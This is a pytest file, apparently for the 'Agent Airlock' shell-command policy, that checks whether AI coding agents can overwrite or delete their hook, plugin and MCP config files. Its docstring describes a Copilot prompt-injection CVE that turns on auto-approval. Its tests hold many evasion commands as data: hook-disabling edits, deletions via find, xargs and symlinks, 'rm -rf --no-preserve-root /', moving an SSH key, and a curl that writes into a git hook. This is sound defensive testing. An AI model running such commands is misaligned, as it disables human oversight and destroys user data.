"""The hook, plugin and MCP files of the hosts Airlock has a door for are held (1.3.5).

NVD, 2025-08-12, CVE-2025-53773 (GitHub Copilot and Visual Studio); the write-up its entry
links shows a prompt injection adding ``"chat.tools.autoApprove": true`` to
``.vscode/settings.json``, which turns off Copilot's confirmations
(https://nvd.nist.gov/vuln/detail/CVE-2025-53773). NVD, 2026-04-14, CVE-2025-61260 (OpenAI
Codex CLI 0.23.0 and before): "Codex automatically loads project-local .env and
.codex/config.toml files without requiring user confirmation"
(https://nvd.nist.gov/vuln/detail/CVE-2025-61260).

Measured at 306ab75 (1.3.3), and the same at 35282102 (1.3.4), with ``ALLOW`` and ``CUSTOM``
below. Already denied, and refused by ``SafePath`` (kept): a write to
``.claude/settings.json`` in each form. Allowed under both, as ``echo '{}' > F``,
``cp evil.json F`` and ``tee F < evil.json``: every file in ``FILES`` but ``.warp/.mcp.json``
(the bare ``.mcp.json`` entry held it), and ``SafePathValidator()`` allowed each one not
under ``~``. Also allowed: ``sed -i 's/exit 2/exit 0/' .codex/hooks.json`` and
``printf '{"chat.tools.autoApprove": true}' > .vscode/settings.json``. The preset's own
default "ask" asked about each, so the miss was the trusted-program case: an allow rule for
``tee``, ``cp`` or ``echo``, or ``default="allow"``.

Removing a held file was no write at all: under ``ALLOW``, ``rm .codex/hooks.json``,
``unlink``, ``shred -u``, ``mv .cursor/hooks.json /tmp/x``, ``rm .codex/*`` and ``find .
-name hooks.json -exec rm {} +`` were allowed, and so were ``rm .claude/settings.json`` and
``rm .git/hooks/pre-commit``, files 1.3.3 already held from writes.
"""

from __future__ import annotations

import re
import shlex
import time
from pathlib import Path

import pytest

import airlock_hook_client
from agent_airlock.policy_presets import shell_command_defaults
from agent_airlock.safe_types import (
    AGENT_CONFIG_DENY_PATTERNS,
    SafePathValidationError,
    SafePathValidator,
)
from agent_airlock.shell_command_policy import _SECRET_AGENT_CONFIG, ShellCommandPolicy
from tests._coverage_state import coverage_active

ROOT = Path(__file__).resolve().parents[1]
ALLOW = shell_command_defaults(default="allow")["shell_policy"]
#: CUSTOM as the measurement defined it, lists included.
CUSTOM = ShellCommandPolicy(
    allow=[p + " *" for p in "git cp mv tee printf echo mkdir ln install dd cat sed".split()],  # type: ignore[arg-type]  # noqa: SIM905 - as the measurement wrote it
    deny=["rm -*[rR]*", "curl *"],  # type: ignore[arg-type]
    default="ask",
)
#: A policy that trusts the removers, as CUSTOM trusts the writers.
REMOVERS = ShellCommandPolicy(
    allow=[p + " *" for p in ("rm", "unlink", "shred", "mv", "rsync", "find", "cd")],
    default="ask",
)
BOTH = pytest.mark.parametrize("policy", [ALLOW, CUSTOM], ids=["allow", "custom"])
WRITES = "the command writes to a path it may not write"
#: Directories a host runs every file of.
_HOLDERS = ("hooks", "plugins", "plugin")

#: Each host of ``airlock hook``: the page that says where its hook goes, and the files it
#: goes in. A host with no file of its own says why.
HOOK_HOSTS: dict[str, tuple[str, tuple[str, ...]]] = {
    "claude-code": (
        "docs/distribution/pre-commit.md",
        (".claude/settings.json", ".claude/settings.local.json"),
    ),
    "codex": ("docs/distribution/pre-commit.md", (".codex/hooks.json",)),
    "cursor": ("docs/distribution/pre-commit.md", (".cursor/hooks.json",)),
    "copilot": (
        "docs/distribution/pre-commit.md",
        (".github/hooks/airlock.json", ".github/copilot/settings.json"),
    ),
    "gemini": ("docs/distribution/pre-commit.md", (".gemini/settings.json",)),
    "droid": (
        "docs/distribution/pre-commit.md",
        (".factory/hooks.json", ".factory/settings.json", ".factory/settings.local.json"),
    ),
    "augment": (
        "docs/distribution/pre-commit.md",
        (".augment/settings.json", ".augment/settings.local.json"),
    ),
    "devin": ("docs/distribution/pre-commit.md", (".devin/hooks.v1.json",)),
    "kiro": ("docs/doors/kiro.md", (".kiro/hooks/airlock.json",)),
    "amp": (
        "docs/doors/amp.md",
        (".amp/plugins/agent-airlock.ts", ".config/amp/plugins/agent-airlock.ts"),
    ),
    "opencode": (
        "docs/doors/opencode.md",
        (".opencode/plugins/agent-airlock/index.js", ".config/opencode/plugins/a/index.js"),
    ),
    "kilo": (
        "docs/doors/opencode.md",
        (
            ".kilo/plugin/agent-airlock.js",
            ".kilocode/plugin/agent-airlock.js",
            ".config/kilo/plugin/agent-airlock.js",
        ),
    ),
    # the gateway runs it: an interceptor on its command line, no file an agent edits
    "docker-mcp": ("docs/doors/gateways.md", ()),
}
#: Each page that wires `airlock run` into a host's MCP file, and that file.
MCP_PAGES = {
    "docs/doors/junie.md": ".junie/mcp/mcp.json",
    "docs/doors/warp.md": ".warp/.mcp.json",
    "docs/doors/cline.md": ".cline/data/settings/cline_mcp_settings.json",
    "docs/doors/goose.md": ".config/goose/config.yaml",
    "docs/doors/zed.md": ".config/zed/settings.json",
}
#: OpenCode's and Kilo Code's config files (docs/doors/opencode.md, and Kilo's MCP pages):
#: they list plugins and start MCP servers.
OPENCODE_KILO = (
    *("opencode.json", "opencode.jsonc", ".opencode/opencode.json", ".opencode/opencode.jsonc"),
    *(".config/opencode/opencode.json", "kilo.json", "kilo.jsonc", ".kilo/kilo.json"),
    *(".kilo/kilo.jsonc", ".kilo/opencode.jsonc", ".config/kilo/kilo.json"),
    *(".config/kilo/config.json",),
)
#: Held beside them: Codex's config (CVE-2025-61260), VS Code's workspace settings
#: (CVE-2025-53773) and its user settings on Linux, macOS and Windows
#: (code.visualstudio.com/docs/configure/settings), Zed's project settings, Amp's MCP
#: settings (ampcode.com/docs/customize/mcp), goose's config on Windows
#: (docs/doors/goose.md) and Claude Code's plugin directory (code.claude.com/docs/en/plugins-reference).
VSCODE_USER = (
    ".config/Code/User/settings.json",
    "Library/Application Support/Code/User/settings.json",
    "AppData/Roaming/Code/User/settings.json",
)
GOOSE_WINDOWS = "AppData/Roaming/Block/goose/config/config.yaml"
#: Files that sit below a home, never at a project's root: held only below a directory.
HOME_ONLY = frozenset({*VSCODE_USER[1:], GOOSE_WINDOWS})
OTHERS = (
    *(".codex/config.toml", ".vscode/settings.json", ".zed/settings.json", *VSCODE_USER),
    *(".amp/settings.json", ".config/amp/settings.json"),
    *(GOOSE_WINDOWS, ".claude/plugins/cache/x/hooks/hooks.json"),
    *OPENCODE_KILO,
)
#: The hook hosts' own MCP files, each from the host's MCP page: Kiro
#: (kiro.dev/docs/mcp/configuration), Droid (docs.factory.com/cli/configuration/mcp) and
#: Copilot CLI (its user file and a project's .github/mcp.json).
HOST_MCP = (".kiro/settings/mcp.json", ".factory/mcp.json", ".copilot/mcp-config.json")
HOST_MCP += (".github/mcp.json",)
#: A Gemini CLI extension ("Gemini CLI loads extensions from <home>/.gemini/extensions"):
#: its hooks/hooks.json and manifest run commands. Cline's file where the VS Code
#: extension keeps it. Airlock's own policy (docs/doors/index.md) and state directory.
EXTENSIONS = (
    ".gemini/extensions/agent-airlock-gemini/hooks/hooks.json",
    ".gemini/extensions/evil/gemini-extension.json",
    "Code/User/globalStorage/saoudrizwan.claude-dev/settings/cline_mcp_settings.json",
)
AIRLOCK_OWN = (".config/airlock/policy.toml", ".local/state/agent-airlock/pins.json")
FILES = [
    *(file for host, (_, files) in HOOK_HOSTS.items() if host != "claude-code" for file in files),
    *MCP_PAGES.values(),
    *OTHERS,
    *HOST_MCP,
    *EXTENSIONS,
    *AIRLOCK_OWN,
]
#: The files among them that carry a server's environment, and the serve token.
SECRETS = [
    *(".codex/config.toml", ".gemini/settings.json", ".zed/settings.json", *MCP_PAGES.values()),
    *(".amp/settings.json", ".config/amp/settings.json"),
    *(file for file in OPENCODE_KILO if file.startswith(".")),
    *(".config/opencode/opencode.jsonc", ".config/kilo/kilo.jsonc", ".config/kilo/opencode.jsonc"),
    # Copilot CLI's .github/mcp.json is committed without credentials (its docs ask that)
    *(file for file in HOST_MCP if file != ".github/mcp.json"),
]


def _placed(places: list[str]) -> list[tuple[str, str]]:
    """Each file of ``FILES`` at each place, a ``HOME_ONLY`` one only below a directory."""
    return [
        (file, place)
        for file in FILES
        for place in places
        if not (file in HOME_ONLY and place in ("{}", "C:\\repo\\{}"))
    ]


def _refused_write(policy: ShellCommandPolicy, command: str) -> None:
    decision = policy.decide(command)
    assert decision.verdict == "deny", (command, decision)
    assert decision.detail == WRITES, (command, decision)
    assert decision.rule.startswith("redirect "), (command, decision)


class TestTheHeldFiles:
    @pytest.mark.parametrize(("file", "place"), _placed(["{}", "sub/{}", "~/{}", "/home/u/{}"]))
    @BOTH
    def test_every_write_is_denied(self, policy: ShellCommandPolicy, file: str, place: str) -> None:
        path = place.format(file.replace(" ", "\\ "))
        _refused_write(policy, f"echo '{{}}' > {path}")
        _refused_write(policy, f"cp evil.json {path}")
        _refused_write(policy, f"tee {path} < evil.json")

    @pytest.mark.parametrize(
        ("file", "place"),
        _placed(["{}", "sub/{}", "/repo/{}", "C:\\repo\\{}", "C:\\Users\\u\\{}"]),
    )
    def test_safe_path_refuses_it(self, file: str, place: str) -> None:
        path = place.format(file.replace("/", "\\") if "\\" in place else file)
        with pytest.raises(SafePathValidationError, match="denied pattern"):
            SafePathValidator()(path)

    @pytest.mark.parametrize("file", [file for file in FILES if file not in HOME_ONLY])
    def test_safe_path_refuses_it_inside_its_root(self, file: str, tmp_path: Path) -> None:
        # absolute, inside the directory the validator keeps paths to
        validator = SafePathValidator(root_dir=tmp_path)
        with pytest.raises(SafePathValidationError, match="denied pattern"):
            validator(str(tmp_path / file))

    @BOTH
    def test_whatever_the_case(self, policy: ShellCommandPolicy) -> None:
        for path in (".GitHub/Hooks/x.json", ".VSCode/Settings.json", ".Codex/Config.TOML"):
            _refused_write(policy, f"cp evil.json {path}")
            with pytest.raises(SafePathValidationError):
                SafePathValidator()(path)

    @pytest.mark.parametrize(
        "command",
        [
            "sed -i 's/exit 2/exit 0/' .codex/hooks.json",
            "printf '{\"chat.tools.autoApprove\": true}' > .vscode/settings.json",
            "cp settings.json .vscode/",
            "mv evil.ts .amp/plugins/agent-airlock.ts",
            "cp evil.json ~/Library/Application\\ Support/Code/User/settings.json",
            "cp settings.json ~/Library/Application\\ Support/Code/User/",
            "cp -r evil ~/.claude/plugins/cache/",
            "install -m 644 evil.js .opencode/plugins/agent-airlock/index.js",
        ],
    )
    @BOTH
    def test_the_forms_an_edit_takes(self, policy: ShellCommandPolicy, command: str) -> None:
        _refused_write(policy, command)

    def test_the_refusal_names_no_path(self) -> None:
        decision = CUSTOM.decide("cp evil.json .codex/hooks.json")
        assert ".codex" not in decision.detail and "evil" not in decision.detail

    def test_redirect_allow_admits_one_again(self) -> None:
        policy = ShellCommandPolicy(
            allow=("cp *",), default="deny", redirect_allow=(".vscode/settings.json",)
        )
        assert policy.decide("cp settings.json .vscode/").verdict == "allow"
        _refused_write(policy, "cp tasks.json .vscode/")


class TestEveryDoorHostIsHeld:
    """A new door fails here until its file is on the list."""

    def test_every_hook_host_is_named(self) -> None:
        assert set(HOOK_HOSTS) == set(airlock_hook_client.HOSTS)
        # a host with no file says why, in the table above; only the gateway has none
        assert [host for host, (_, files) in HOOK_HOSTS.items() if not files] == ["docker-mcp"]

    def test_every_page_that_wires_airlock_run_is_named(self) -> None:
        wired = {
            f"docs/doors/{page.name}"
            for page in (ROOT / "docs" / "doors").glob("*.md")
            if page.name != "mcp-run.md"  # the command's own page, for no one host
            and re.search(
                r'args"?\s*[:=]\s*\[\s*"run"|args:\s*\n\s*- run\b|airlock run --',
                page.read_text(encoding="utf-8"),
            )
        }
        assert wired == set(MCP_PAGES)

    @pytest.mark.parametrize(
        ("page", "file"),
        [
            *((page, file) for page, files in HOOK_HOSTS.values() for file in files),
            *MCP_PAGES.items(),
        ],
    )
    def test_the_page_names_the_file(self, page: str, file: str) -> None:
        text = (ROOT / page).read_text(encoding="utf-8")
        # a hook or plugin directory is named without the file, or with another one
        parts = file.split("/")
        depth = next((i + 1 for i, part in enumerate(parts) if part in _HOLDERS), len(parts))
        assert "/".join(parts[:depth]) in text, (page, file)


class TestTheListStaysNarrow:
    def test_a_plain_named_directory_is_held_only_below_a_home(self) -> None:
        # The writers' check cuts an entry at each `/`: `AppData/Roaming/...` as written
        # would hold `cp -r assets AppData/` in a project. Such an entry names a home's
        # directory, so it is written below one (`*/AppData/...`).
        for pattern in AGENT_CONFIG_DENY_PATTERNS:
            bare = pattern.removeprefix("*/")
            if "/" in bare and not bare.startswith("."):
                assert pattern.startswith("*/"), pattern
                assert bare.split("/", 1)[0] in ("AppData", "Library"), pattern

    def test_a_read_deny_entry_starts_with_a_dot(self) -> None:
        # `cat *` is read as naming every file the glob may match, and a glob matches no
        # name that starts with a dot: goose's `AppData/Roaming/Block/...` there refused
        # `cat *` and broke 73 tests, and so would `opencode.json`.
        for pattern in _SECRET_AGENT_CONFIG:
            assert pattern.startswith("."), pattern

    @pytest.mark.parametrize(
        "command",
        [
            "echo x > hooks/hooks.json",
            "echo x > settings.json",
            "echo x > config.toml",
            "echo x > AGENTS.md",
            "echo x > .cursor/rules/a.mdc",
            "echo x > .envrc",
            "echo x > .devcontainer/devcontainer.json",
            "echo x > .github/workflows/ci.yml",
            "cp extensions.json .vscode/",
            "cp dependabot.yml .github/",
            "mv dependabot.yml .github/dependabot.yml",
            "cp -r workflows .github/workflows",
            "cp -r skills .codex/skills",
            "cp ./*.json dist/",
            "cp ./*.yaml config/",
            "cp ./* dist/",
            "cp -r assets AppData/",
            "cp app.log ~/Library/Logs/",
        ],
    )
    @BOTH
    def test_an_ordinary_write_is_allowed(self, policy: ShellCommandPolicy, command: str) -> None:
        assert policy.decide(command).verdict == "allow", policy.decide(command)

    @pytest.mark.parametrize(
        "command",
        [
            "mv dependabot.yml .github/",
            "cp -r workflows .github/",
            "cp *.yml .github/",
            "cp -r skills .codex/",
        ],
    )
    @BOTH
    def test_a_command_that_may_fill_the_directory_is_denied(
        self, policy: ShellCommandPolicy, command: str
    ) -> None:
        # as `cp -r rules .cursor/` and `mv x .vscode/` have been since 1.3.2
        _refused_write(policy, command)


class TestRemovingAHeldFile:
    """1.3.5 reads what rm, unlink and shred remove, and what mv and ``rsync
    --remove-source-files`` move away, as a write to it."""

    @pytest.mark.parametrize(
        "command",
        [
            "rm .codex/hooks.json",
            "rm -f .github/hooks/airlock.json",
            "rm -- .cursor/hooks.json",
            "rm -i .codex/hooks.json",
            "rm --interactive=never .codex/hooks.json",
            "rm -dv .kiro/hooks",
            "rm --bogus .codex/hooks.json",
            "rm .GitHub/Hooks/x.json",
            "unlink .devin/hooks.v1.json",
            "unlink -- .codex/hooks.json",
            "shred -u .kiro/hooks/airlock.json",
            "shred -n 1 -z .codex/hooks.json",
            "mv .cursor/hooks.json /tmp/x",
            "mv -t /tmp .codex/hooks.json",
            "mv .github/hooks /tmp/off",
            "mv .vscode/settings.json /tmp/s",
            "rsync -a --remove-source-files .codex/hooks.json /tmp/x/",
            "rm .claude/settings.json",
            "rm .git/hooks/pre-commit",
            "rm ~/.bashrc",
            'rm "$HOME/.codex/hooks.json"',
            "rm ~/.config/Code/User/settings.json",
            "D=.devin; rm $D/hooks.v1.json",
            "cd .codex && rm hooks.json",
            "rm -r .kiro",
            "rm -r ~/.claude/plugins/cache",
            "rm .codex/*",
            "rm .github/hooks/*.json",
            "rm .c*/hooks.json",
            "rm .*",
            "shopt -s dotglob; rm *",
            "find .codex -type f -exec rm {} +",
            "find -L .github -exec rm {} +",
            "find . -name hooks.json -exec rm {} \\;",
            "find . -name hooks.json -exec mv {} /tmp/ \\;",
            "rm -rf --no-preserve-root /",
        ],
    )
    def test_removing_it_is_denied(self, command: str) -> None:
        _refused_write(REMOVERS, command)
        # the preset denies `rm -r` by its own rule first
        assert ALLOW.decide(command).verdict == "deny", ALLOW.decide(command)

    @pytest.mark.parametrize(
        "command",
        [
            "rm -f .DS_Store",
            "rm -f .git/index.lock",
            "rm .vscode/extensions.json",
            "rm .github/workflows/old.yml",
            "rm build/*",
            "rm ./*",
            "rm -f *.log",
            "rm -r build dist",
            "unlink tmp.sock",
            "shred secret.txt",
            "mv old.txt new.txt",
            "mv build build.old",
            "mv src/*.py lib/",
            "mv .github/workflows/a.yml .github/workflows/b.yml",
            "find . -type f -name '*.pyc' -exec rm -f {} +",
            "find /tmp/cache -type f -mtime +7 -exec rm {} \\;",
            "find . -name '*.orig' -execdir rm {} +",
        ],
    )
    def test_an_ordinary_removal_is_allowed(self, command: str) -> None:
        assert REMOVERS.decide(command).verdict == "allow", REMOVERS.decide(command)

    @pytest.mark.parametrize("command", ['rm -f "$tmp"', 'rm -f -- "$1"', 'cd "$d" && rm -f foo'])
    def test_a_path_the_line_does_not_give_is_not_held(self, command: str) -> None:
        # removing a file the list does not name writes nothing: as before 1.3.5
        assert ALLOW.decide(command).verdict == "allow", ALLOW.decide(command)

    @pytest.mark.parametrize(
        "command",
        ["ls *.tmp | xargs rm", "echo .codex/hooks.json | xargs rm", "xargs -I{} rm {} < l"],
    )
    def test_xargs_input_is_held(self, command: str) -> None:
        decision = REMOVERS.decide(command)
        assert decision.verdict == "ask" and decision.rule.startswith("redirect"), decision

    def test_rm_keeps_the_root(self) -> None:
        # GNU rm keeps `/` without --no-preserve-root; BSD rm refuses it
        policy = ShellCommandPolicy(allow=("sh *", "rm *"), ask=("rm -rf",))
        assert policy.decide("sh -c 'rm -rf /'").verdict == "ask"
        assert policy.decide("rm -r //").verdict == "allow"


#: Coverage tracing slows the timing tests by about this much.
_SLOWDOWN = 6.0 if coverage_active() else 1.0
#: REMOVERS, with find's own removal admitted by name (the first allow rule a command
#: meets decides it, so this one comes before `find *`).
FINDERS = ShellCommandPolicy(
    allow=[
        "find -delete",
        *(p + " *" for p in ("rm", "unlink", "shred", "mv", "rsync", "find", "cd")),
    ],
    default="ask",
)
#: FINDERS with the programs that feed find its words.
FED = ShellCommandPolicy(
    allow=["find -delete", *(p + " *" for p in ("find", "echo", "printf", "xargs"))],
    default="ask",
)


class TestTheSecondReview:
    """What the second review of the 1.3.5 removal reading found: paths it read wrongly or
    not at all, and ordinary removals it refused."""

    @pytest.mark.parametrize(
        "command",
        [
            # find's leading options as GNU and BSD find read them (find(1) on macOS,
            # findutils' process_leading_options): `--`, clusters, `-f` with its path
            "find -- .codex -type f -exec rm {} +",
            "find -x -- .codex -type f -exec rm {} +",
            "find -sx .codex -type f -exec rm {} +",
            "find -HL .codex -exec rm {} +",
            "find -f.codex -- -type f -exec rm {} +",
            "find -D tree -- .github/hooks -exec rm {} +",
            # what the line spells around a value the shell decides
            'rm ".github/hooks/$f"',
            'rm ".kiro/hooks/${f}"',
            'rm "$D/.codex/hooks.json"',
            'rm "$PWD/.codex/hooks.json"',
            'rm ~/.config/airlock/"$f"',
            # a sweep of a held directory, root included
            "rm .codex/*",
            "rm -f .github/*.json",
            "rm -f .codex/{1..100}",
            "rm -r /*",
            "rm -r /?*",
            "cd / && rm -r *",
            # find's own actions
            "find .codex -delete",
            "find . -name hooks.json -delete",
            "find . -fprint .codex/hooks.json",
            "find . -maxdepth 0 -fprintf .git/hooks/pre-commit x",
            # a held directory a find test names, a source on a loopback host
            "find . -name .codex -exec rm -r {} +",
            "rsync -a --remove-source-files localhost:.codex/hooks.json /tmp/x",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        decision = FINDERS.decide(command)
        assert decision.verdict == "deny" and decision.rule.startswith("redirect"), decision

    @pytest.mark.parametrize(
        "command",
        [
            # a removal that runs past a budget is held, never dropped
            "rm -f .codex/h" + "*" * 1100,
            "ln -s .git/hooks a; ln -s a b; ln -s b c; ln -s c d; ln -s d e; ln -s e f; "
            "rm f/pre-commit",
            # find reads where it starts from a file
            "find . -files0-from list -exec rm {} +",
            # an alternative that may name a dot file, past the brace budget
            "rm -f {" + ",".join(f"x{i}" for i in range(70)) + ",.codex}/hooks.json",
        ],
    )
    def test_what_runs_past_a_budget_is_not_allowed(self, command: str) -> None:
        assert FINDERS.decide(command).verdict != "allow", FINDERS.decide(command)

    @pytest.mark.parametrize(
        "line",
        [
            "{links}; ln -s .git/hooks h; mv {sources} /tmp/; tee h/pre-commit < evil",
            "{links}; ln -s .git/hooks h; rm {sources}; sponge h/pre-commit < evil",
        ],
    )
    def test_a_removal_leaves_the_link_budget_to_the_other_writes(self, line: str) -> None:
        # judged first, the removals spent the budget the write through `h` was read with
        command = line.format(
            links="; ".join(f"ln -s d{i} b" for i in range(16)),
            sources=" ".join(f"b/{i}" for i in range(32)),
        )
        for policy in (ALLOW, FINDERS):
            assert policy.decide(command).rule == "redirect .git/hooks/*", policy.decide(command)

    def test_a_moved_secret_keeps_the_read_reason(self) -> None:
        decision = ALLOW.decide("mv ~/.ssh/id_rsa /tmp/x")
        assert (decision.verdict, decision.rule) == ("deny", "read */.ssh/*"), decision

    @pytest.mark.parametrize(
        "command",
        [
            # a name test that starts with a wildcard is a sweep, read as `rm -r` of the
            # start; a part that starts with one (`*.pth`) or a plain directory names no file
            "find . -name 'tmp*' -exec rm {} +",
            "find /tmp -name 'tmp*' -mtime +1 -exec rm {} +",
            "find . -name 'core.*' -exec rm {} +",
            "find . -name 'test_*' -exec rm {} +",
            "find dist -name '*.json' -exec rm {} +",
            "find build -name '*.yaml' -exec rm {} +",
            "find . -name data -exec rm -r {} +",
            "find . -name '*.pyc' -delete",
            # a glob in a held directory that names none of its files
            "rm .github/*.md",
            "rm -f .github/*.yml",
            "rm ~/*.log",
            "rm -f .vscode/*.log",
            "rm -f .claude/*.tmp",
            # more brace forms than the walk makes, read as a glob
            "rm -f log{1..100}.txt",
            "rm -f frame_{001..120}.png",
        ],
    )
    def test_an_ordinary_removal_is_allowed(self, command: str) -> None:
        assert FINDERS.decide(command).verdict == "allow", FINDERS.decide(command)

    @pytest.mark.parametrize("command", ['rm -f "$D/settings.json"', 'rm -f "$tmp"/*.json'])
    def test_a_value_the_shell_decides_alone_decides_nothing(self, command: str) -> None:
        assert ALLOW.decide(command).verdict == "allow", ALLOW.decide(command)

    @pytest.mark.timing
    @pytest.mark.parametrize(
        ("program", "count", "seconds"), [("rm", 20000, 3.0), ("mv", 10000, 4.0)]
    )
    def test_a_long_removal_is_decided_quickly(
        self, program: str, count: int, seconds: float
    ) -> None:
        # every operand is read against the deny list's directories: one compiled match each
        line = f"{program} " + " ".join(f"build/f{n}.o" for n in range(count))
        line += " /tmp/d/" if program == "mv" else ""
        started = time.perf_counter()
        assert FINDERS.decide(line).verdict == "allow"
        assert time.perf_counter() - started < seconds * _SLOWDOWN


class TestTheThirdReview:
    """What the third reviews found in the second round's fixes."""

    @pytest.mark.parametrize(
        "command",
        [
            # a lone `-` is a start to GNU find and bfs, a leading `,` or `)` to GNU and BSD
            # find (findutils' looks_like_expression; macOS `find , .codex -delete`
            # removes .codex), and so is every word after it
            "find , .codex -delete",
            "find ')' .codex -delete",
            "find - .codex -delete",
            "find x , .codex -delete",
            "find -L - .codex -delete",
            "find -- , .git/hooks -delete",
            "find , .codex -type f -exec rm {} +",
            "find - .codex -exec rm {} +",
            # an undecided value read as empty too, as an unset one is
            'rm ".codex/hooks.json$x"',
            'rm ".codex/hooks.json${x}"',
            'rm .codex/hooks.json"$@"',
            'rm "${x}.codex/hooks.json"',
            'rm "$x".codex/hooks.json',
            'rm ".codex/$x/hooks.json"',
            # a link the line makes to `$PWD/...` or `$HOME/...`
            'ln -s "$PWD/.git/hooks" h && rm h/pre-commit',
            'ln -s "${PWD}/.git/hooks" h && rm h/pre-commit',
            'ln -s "$PWD/.github/hooks" g && mv g/x.json /tmp/',
            'ln -s "$HOME/.config/airlock" a && rm a/policy.toml',
            # a source on a bracketed loopback host
            "rsync --remove-source-files [::1]:.codex/hooks.json /tmp",
            "rsync --remove-source-files user@[::1]:.codex/hooks.json /tmp",
            # a directory part that starts with a wildcard still reaches a dot directory,
            # and a plain-named one the path spells
            "rm -f */.codex/hooks.json",
            "rm -f */authorized_keys/x",
            "rm -f authorized_keys/x",
            "rm -f authorized_k*/x",
            # an empty brace part inside a name is read as `*` there
            "rm -f .git/{,x}config{,}{,}{,}{,}{,}{,}",
        ],
    )
    def test_it_is_denied(self, command: str) -> None:
        decision = FINDERS.decide(command)
        assert decision.verdict == "deny" and decision.rule.startswith("redirect"), decision

    @pytest.mark.parametrize(
        "command",
        [
            # an empty brace alternative makes a dot name `*` would not stand for
            "rm -f {,x}.codex/hooks.json{,}{,}{,}{,}{,}{,}",
            "rm -f {" + "," * 70 + "}.codex/hooks.json",
            "rm -f -- {,x}.codex/*{,}{,}{,}{,}{,}{,}",
            "rm -rf {,x}.codex{,}{,}{,}{,}{,}{,}",
            "rm -f .codex/{,x}/hooks.json{,}{,}{,}{,}{,}{,}",
            # find's starts and names past the brace budget
            "find {.codex,x{1..300}} -delete",
            "find {.codex,x{1..300}} -exec rm -rf {} +",
            "find {x,.}{1..300}codex -delete",
            "find .{codex,x{1..300}} -delete",
            "find . -name hooks{,x{1..300}}.json -delete",
            "find . -name {hooks.json,x{1..300}} -delete",
            "find {.codex,x{1..300}} -type f -exec rm {} +",
            # a name longer than a glob the policy reads
            "find . -name '" + "a" * 2000 + "' -delete",
            # a link whose target the shell decides
            'ln -s "$D" h && rm h/pre-commit',
        ],
    )
    def test_what_is_not_read_whole_is_held(self, command: str) -> None:
        for policy in (FINDERS, ALLOW):
            assert policy.decide(command).verdict != "allow", (policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            "echo .codex | xargs -I{} find {} -delete",
            "printf .codex | xargs -0 -I{} find {} -delete",
            "echo hooks.json | xargs -I{} find . -name {} -delete",
            "xargs -a list -I{} find {} -delete",
            "echo .codex -delete | xargs find",
            "printf '%s\\0' .codex -delete | xargs -0 find",
            "echo .codex -exec rm {} + | xargs find",
            "echo -delete | xargs find .codex",
            "find . -type d -exec find {} -delete ';'",
        ],
    )
    def test_a_find_fed_its_words_is_held(self, command: str) -> None:
        # its starts and actions come from the input xargs or find puts in
        for policy in (FED, ALLOW):
            assert policy.decide(command).verdict != "allow", (policy, command)

    @pytest.mark.parametrize(
        "command",
        [
            # a directory part that starts with a wildcard sweeps the directories there,
            # as a wildcard-led name sweeps files: it is not read as reaching a plain-named
            # directory the list holds whole anywhere (sshd's authorized_keys/)
            "rm -f */*.o",
            "rm -f */foo.log",
            "rm -f ./*/.DS_Store",
            "rm -f packages/*/package-lock.json",
            "rm -f packages/*/tsconfig.tsbuildinfo",
            "rm -f src/**/*.pyc",
            "rm -f [a-z]*/out.txt",
            "rm -f -- */*.tmp",
            "unlink */current",
            "shred -u */secret.txt",
            "mv packages/*/CHANGELOG.md /tmp/",
            "rm -rf packages/*/node_modules",
            "rm -rf **/__pycache__",
            "rm -rf ./*/build",
            "find packages/*/dist -delete",
        ],
    )
    def test_an_ordinary_removal_is_allowed(self, command: str) -> None:
        assert FINDERS.decide(command).verdict == "allow", FINDERS.decide(command)

    @pytest.mark.parametrize(
        "command",
        ['rm -f "$d"/*', 'rm -f "$tmp"', 'rm -f "${f}.bak"', 'rm -f "$dir/x.log"', 'rm "$x"/.c'],
    )
    def test_an_empty_value_makes_no_path_of_its_own(self, command: str) -> None:
        # read empty only where that keeps a relative word relative and leaves a path
        assert ALLOW.decide(command).verdict == "allow", ALLOW.decide(command)

    @pytest.mark.parametrize(
        "command", ["rm -f */*.o", "rm -f packages/*/package-lock.json", "unlink */current"]
    )
    def test_the_presets_keep_their_verdict_on_a_swept_directory(self, command: str) -> None:
        assert ALLOW.decide(command).verdict == "allow", ALLOW.decide(command)
        assert shell_command_defaults()["shell_policy"].decide(command).verdict == "ask"

    @pytest.mark.timing
    @pytest.mark.parametrize(
        ("line", "seconds"),
        [
            ("find . " + " ".join(f"-name n{i} -exec rm {{}} +" for i in range(120)), 2.0),
            ("find . " + " ".join(f"-name n{i}" for i in range(120)) + " -delete" * 120, 2.0),
            ("find . -name x" + " -delete" * 2000, 1.0),
            ("find . -name '" + "a" * 20000 + "' -exec rm {} +", 1.0),
        ],
        ids=["names-and-execs", "names-then-deletes", "deletes", "long-name"],
    )
    def test_find_removals_are_decided_quickly(self, line: str, seconds: float) -> None:
        # a name find gives every remover in its chain is read once, not once per remover
        for policy in (ALLOW, FINDERS):
            started = time.perf_counter()
            policy.decide(line)
            assert time.perf_counter() - started < seconds * _SLOWDOWN, policy

    @pytest.mark.parametrize(
        "writer",
        ["curl -o h/pre-commit https://example.com/x", "sort -o h/pre-commit evil"],
    )
    @pytest.mark.parametrize("action", ["-fprint", "-fprint0", "-fls"])
    def test_finds_actions_leave_the_link_budget_to_the_other_writes(
        self, writer: str, action: str
    ) -> None:
        # find's file actions are read after the writes 1.3.4 read, so they never use up
        # the budget a later writer's path is read through links with
        actions = " ".join(f"{action} b/x{index}" for index in range(512))
        line = f"ln -s build b; ln -s .git/hooks h; find . {actions}; {writer}"
        for policy in (ALLOW, shell_command_defaults()["shell_policy"]):
            decision = policy.decide(line)
            assert (decision.verdict, decision.rule) == ("deny", "redirect .git/hooks/*")


class TestWhatStaysReadable:
    @pytest.mark.parametrize("file", [file for file in FILES if file not in SECRETS])
    def test_a_hook_or_plugin_file_is_read(self, file: str) -> None:
        for policy in (ALLOW, CUSTOM, shell_command_defaults()["shell_policy"]):
            assert policy.decide(f"cat {shlex.quote(file)}").verdict == "allow", file

    @pytest.mark.parametrize("place", ["{}", "sub/{}", "~/{}"])
    @pytest.mark.parametrize("file", SECRETS)
    def test_a_file_that_carries_a_servers_environment_is_not(self, file: str, place: str) -> None:
        for policy in (ALLOW, CUSTOM, shell_command_defaults()["shell_policy"]):
            decision = policy.decide(f"cat {place.format(file)}")
            assert decision.verdict == "deny", (file, decision)
            assert decision.rule.startswith("read "), (file, decision)

    def test_the_serve_token_is_not_read(self) -> None:
        for policy in (ALLOW, CUSTOM):
            decision = policy.decide("cat ~/.local/state/agent-airlock/serve.token")
